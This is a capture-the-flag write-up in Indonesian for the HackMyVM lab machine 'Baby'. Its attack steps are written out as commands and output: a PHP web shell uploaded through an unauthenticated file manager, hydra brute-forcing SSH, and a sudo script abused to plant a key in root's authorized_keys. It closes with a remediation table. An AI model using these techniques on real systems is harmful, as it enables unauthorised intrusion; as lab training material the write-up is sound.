# HackMyVM: Baby Write-up (Bahasa Indonesia)

| Kolom | Nilai |
| --- | --- |
| Platform | HackMyVM |
| Mesin | Baby |
| Kesulitan | Easy |
| Layanan | `22/tcp` OpenSSH 8.4p1, `80/tcp` Apache 2.4.62, PHP 8.3.19 |
| Kerentanan | Upload tanpa login di file manager PHP custom (CWE-306, CWE-434), tanpa CVE |
| Tanggal | 2026-11-30 |

Di port 80 ada file manager PHP yang nerima upload tanpa login. Jadi kita tinggal taruh web shell, dan langsung masuk sebagai `www-data`. Di `/etc/passwd`, kolom GECOS milik `aaa` nyimpen petunjuk password: `root`. Ternyata password itu kepakai juga buat `aaa`, `bbb`, dan `ccc`. User `ccc` boleh menjalankan `/opt/ccc.sh` sebagai root tanpa password, dan skrip itu nyalin public key kita ke `authorized_keys` milik root. Dari situ tinggal SSH sebagai root.

Di sini juga gak ada CVE. File manager-nya custom, jadi celahnya ada di login yang gak ada, validasi upload yang gak ada, dan petunjuk password di `/etc/passwd`.

```mermaid
flowchart LR
    A["80/tcp<br/>Simple PHP File Manager"] -->|"upload webshell.php"| B["www-data"]
    B -->|"GECOS di /etc/passwd"| C["aaa / bbb / ccc<br/>password: root"]
    C -->|"sudo /opt/ccc.sh"| D["authorized_keys root"]
    D -->|"ssh -i id_rsa root"| E["root"]
```

## 1. Recon

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nmap -sC -sV 192.168.1.12
Starting Nmap 7.98 ( https://nmap.org ) at 2026-11-30 15:58 +0700
Nmap scan report for 192.168.1.12
Host is up (0.0056s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Cuma port 22 dan 80 yang kebuka. SSH butuh kredensial yang belum kita punya, jadi jalan masuknya lewat web. Cookie `_sfm_xsrf` kasih tahu aplikasi apa yang dipakai:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -sI http://192.168.1.12/
HTTP/1.1 200 OK
Server: Apache/2.4.62 (Debian)
Set-Cookie: _sfm_xsrf=823ac2272c505dafcc6a857c4a8f7a2f
Content-Type: text/html; charset=UTF-8
```

`-sI` bikin curl ngirim HEAD request, jadi yang balik cuma header. `_sfm_xsrf` itu token anti-CSRF punya Simple PHP File Manager (John Campbell, MIT). Halamannya kebuka tanpa login.

<img src="ui-web.png" alt="Halaman Simple PHP File Manager di 192.168.1.12" width="100%">

## 2. Web shell sebagai www-data

File manager-nya nerima file PHP, dan Apache langsung menjalankannya. Form upload-nya ngirim `do=upload` dan naruh file di `file_data`, dan token XSRF-nya udah ada di halaman, jadi upload lewat browser cukup buat langkah ini. Simpan file ini sebagai `webshell.php`:

```php
<?php
if(isset($_GET['cmd'])){
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
?>
```

Upload lewat form (token XSRF dikirim otomatis oleh halaman), lalu jalankan perintah lewat parameter `cmd`:

<img src="uploaded-shell.png" alt="File manager menampilkan webshell.php setelah upload" width="100%">

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s "http://192.168.1.12/webshell.php?cmd=id"
<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre>
```

Jadi satu perintah per request. Biar gak capek ngetik, saya pakai helper ini:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r() { curl -s -G "http://192.168.1.12/webshell.php" --data-urlencode "cmd=$1"; }
```

Semua balasan dibungkus `<pre>`, jadi pembungkusnya gak saya tulis lagi mulai dari sini.

Kenapa upload-nya berhasil: handler di `index.php` (dibaca lewat shell) percaya aja sama folder dan nama file yang dikirim browser:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'sed -n "76,81p" /var/www/html/index.php'
} elseif ($_POST['do'] == 'upload') {
	var_dump($_POST);
	var_dump($_FILES);
	var_dump($_FILES['file_data']['tmp_name']);
	var_dump(move_uploaded_file($_FILES['file_data']['tmp_name'], $file.'/'.$_FILES['file_data']['name']));
	exit;
}
```

## 3. Petunjuk di /etc/passwd

`/etc/passwd`:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'cat /etc/passwd'
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
bbb:x:1002:1002:,,,:/home/bbb:/bin/bash
ccc:x:1003:1003:,,,:/home/ccc:/bin/bash
```

GECOS itu kolom kelima yang isinya bebas. Di akun `aaa` isinya `pa**wd -> root`, yang kalau dibaca ya berarti passwordnya `root`. Ketiga user pakai `/bin/bash`, jadi semuanya bisa login lewat SSH.

<img src="passwd-hint.png" alt="Balasan web shell menampilkan /etc/passwd dengan petunjuk aaa" width="100%">

Sebelum ninggalin shell, cek jalur lokal yang biasanya nyampe root: hak sudo, binary SUID, file yang bisa ditulis, dan apa pun yang dijalankan root pakai timer. Di sini tiga yang pertama buntu. `sudo` gak bisa minta password karena gak ada terminal, program SUID (yang berjalan sebagai root) cuma bawaan Debian, dan file yang bisa ditulis oleh `www-data` cuma dua, dua-duanya di folder web.

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'sudo -l 2>&1'
sudo: a terminal is required to read the password; either use the -S option to read from standard input or configure an askpass helper
sudo: a password is required

┌──(nothspec㉿Nothspec)-[~]
└─$ r 'find / -perm -4000 -type f 2>/dev/null'
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/su
/usr/bin/umount
/usr/bin/pkexec
/usr/bin/sudo
/usr/bin/passwd
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/libexec/polkit-agent-helper-1

┌──(nothspec㉿Nothspec)-[~]
└─$ r 'find / -writable -type f 2>/dev/null | grep -v -E "^/(proc|sys|dev)"'
/var/www/html/webshell.php
/var/www/html/index.php
```

`grep -v` ngebuang `/proc`, `/sys`, dan `/dev`; mount itu memang bisa ditulis dan cuma nambah noise. Gak ada yang bisa ditulis di luar folder web, jadi pertanyaan berikutnya apa yang root biarin kebuka dengan sengaja. Ada dua hal yang menunjuk ke langkah berikutnya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'ls -la /opt'
-rwx------ 1 root root 69 Oct 12  2025 ccc.sh

┌──(nothspec㉿Nothspec)-[~]
└─$ r 'grep -E "^PermitRootLogin" /etc/ssh/sshd_config'
PermitRootLogin yes
```

`/opt` punya skrip 69 byte milik root yang namanya mengacu ke user `ccc`, dan root boleh login lewat SSH. Jadi urutannya: cari password dulu (langkah 4), baru pakai akun `ccc`.

---

## 4. Mencari password dari petunjuk

Petunjuk `pa**wd -> root` gampangnya dibaca: passwordnya `root`. Karena ketiga user dibuat berbarengan, satu daftar password kita coba ke ketiganya sekaligus.

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ cat users.txt
aaa
bbb
ccc

┌──(nothspec㉿Nothspec)-[~]
└─$ cat passwords.txt
root
baby
password
password1
passw0rd
P@ssw0rd
123456
qwerty
admin
letmein
welcome
...
```

Terus tembak kredensialnya ke SSH:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ hydra -L users.txt -P passwords.txt -t 16 -I ssh://192.168.1.12
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak
[DATA] attacking ssh://192.168.1.12:22/
[22][ssh] host: 192.168.1.12   login: aaa   password: root
[22][ssh] host: 192.168.1.12   login: bbb   password: root
[22][ssh] host: 192.168.1.12   login: ccc   password: root
1 of 1 target successfully completed, 3 valid passwords found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-11-30 17:20:34
```

Ketiganya cocok dengan password `root`. Kita cek login langsung biar yakin:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ssh aaa@192.168.1.12
aaa@192.168.1.12's password:
aaa@Baby:~$ id
uid=1001(aaa) gid=1001(aaa) groups=1001(aaa)
```

Jalankan `sudo -l` di tiap akun, hasilnya seperti tabel ini.

| User | Password | Hak sudo |
| --- | --- | --- |
| `aaa` | `root` | `(ALL) NOPASSWD: /usr/bin/wc` |
| `bbb` | `root` | `(ALL) NOPASSWD: /usr/bin/ls` |
| `ccc` | `root` | `(ALL) NOPASSWD: /opt/ccc.sh` |

`NOPASSWD` artinya sudo gak akan nanya password. `wc` dan `ls` gak ngasih shell. Yang penting itu `ccc`:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ssh ccc@192.168.1.12
ccc@192.168.1.12's password:

ccc@Baby:~$ sudo -l
Matching Defaults entries for ccc on Baby:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User ccc may run the following commands on Baby:
    (ALL) NOPASSWD: /opt/ccc.sh
```

---

## 5. Dari ccc ke root

Skrip `/opt/ccc.sh` gak bisa dibaca oleh `ccc`, jadi jalankan dulu aja. Pesan errornya malah kasih tahu skrip itu butuh apa:

```bash
ccc@Baby:~$ sudo /opt/ccc.sh
cp: cannot stat '/home/ccc/.ssh/id_rsa.pub': No such file or directory
```

Intinya skrip mau nyalin public key `ccc` ke tempat milik root. Karena file-nya belum ada, penyalinan gagal.

Bikin pasangan kunci dulu. Private key tetap dipegang `ccc`, yang disalin nanti public key-nya:

```bash
ccc@Baby:~$ mkdir -p ~/.ssh
ccc@Baby:~$ ssh-keygen -t rsa -b 2048 -N "" -f ~/.ssh/id_rsa
```

`-N ""` bikin passphrase kosong biar key bisa dipakai tanpa prompt, dan `-f` nulis ke path yang dibaca skrip.

Jalankan skripnya lagi:

```bash
ccc@Baby:~$ sudo /opt/ccc.sh
ccc@Baby:~$ echo $?
0
```

`authorized_keys` itu daftar kunci yang boleh login sebagai user tersebut. Karena skrip tadi jalan sebagai root, kunci kita sekarang ada di daftar kunci root. Login pakai private key yang cocok:

```bash
ccc@Baby:~$ ssh -i ~/.ssh/id_rsa root@127.0.0.1
root@Baby:~# id
uid=0(root) gid=0(root) groups=0(root)
```

Sekarang kita sudah root, jadi isi skripnya bisa dibaca. Ternyata isinya persis seperti yang disiratkan error tadi:

```bash
root@Baby:~# cat /opt/ccc.sh
#!/bin/bash

cp /home/ccc/.ssh/id_rsa.pub /root/.ssh/authorized_keys
```

Perintah `ssh` tadi tetap dijalankan oleh `ccc`. Yang berubah adalah sesi barunya: sshd mencocokkan private key kita dengan public key di `/root/.ssh/authorized_keys`, lalu membuka shell sebagai root. Ini beda dengan `sudo /opt/ccc.sh`, yang cuma menjalankan satu skrip sebagai root dan prompt tetap `ccc`.

Login root dari jaringan juga berhasil, karena `PermitRootLogin yes` aktif.

---

## 6. Flag

```bash
root@Baby:~# cat /home/bbb/user.txt
--- Objective Secured ---

root@Baby:~# cat /root/root.txt
--- Objective Secured ---
```

| Flag | Path | Catatan |
| --- | --- | --- |
| User | `/home/bbb/user.txt` | `-rwx------ root root`. File-nya ada di home `bbb`, tapi pemiliknya root, jadi `bbb` sendiri gak bisa baca. Flag ini baru bisa diambil setelah kita jadi root |
| Root | `/root/root.txt` | `-rw-r--r-- root root` |

---

## 7. Apa yang salah, dan cara memperbaikinya

| # | Temuan | Dampak | Perbaikan |
| --- | --- | --- | --- |
| 1 | Simple PHP File Manager dipasang tanpa login, folder web bisa ditulis, dan upload gak divalidasi | Siapa pun bisa jalanin perintah sebagai `www-data` | Hapus file manager-nya dari server, atau aktifkan blok password, cek ekstensi dan tipe file, simpan upload di luar folder web, cabut izin eksekusi |
| 2 | `var_dump()` masih ketinggalan di handler upload | Bocorin data POST dan path file sementara | Hapus output debug-nya |
| 3 | Password lemah dan dipakai bareng (`root`) buat `aaa`, `bbb`, `ccc`, plus petunjuknya ditaruh di kolom GECOS | Ketiga akun gampang ditebak | Pakai password unik dan kuat, jangan taruh petunjuk password di `/etc/passwd` |
| 4 | `sudo NOPASSWD` di skrip yang nyalin file milik penyerang ke daftar kunci root | `ccc` langsung bisa jadi root | Jangan biarin skrip privileged percaya sama file milik user; pakai kunci khusus milik root atau matikan fitur salin kunci |
| 5 | `PermitRootLogin yes` | Login root pakai kunci bisa dilakukan dari jaringan mana pun | `PermitRootLogin prohibit-password` (atau `no`) dan batasi `AllowUsers` |
| 6 | User lokal dan aturan sudo tambahan yang gak kepakai (`aaa`, `bbb` dengan `wc` dan `ls`) | Nambah bagian yang bisa diserang | Hapus akun dan aturan sudo yang gak dipakai |

Empat kesalahan kecil yang bikin root bisa diambil: upload tanpa login, petunjuk password di `/etc/passwd`, password yang dipakai berulang, dan skrip sudo yang memasang kunci penyerang untuk root.
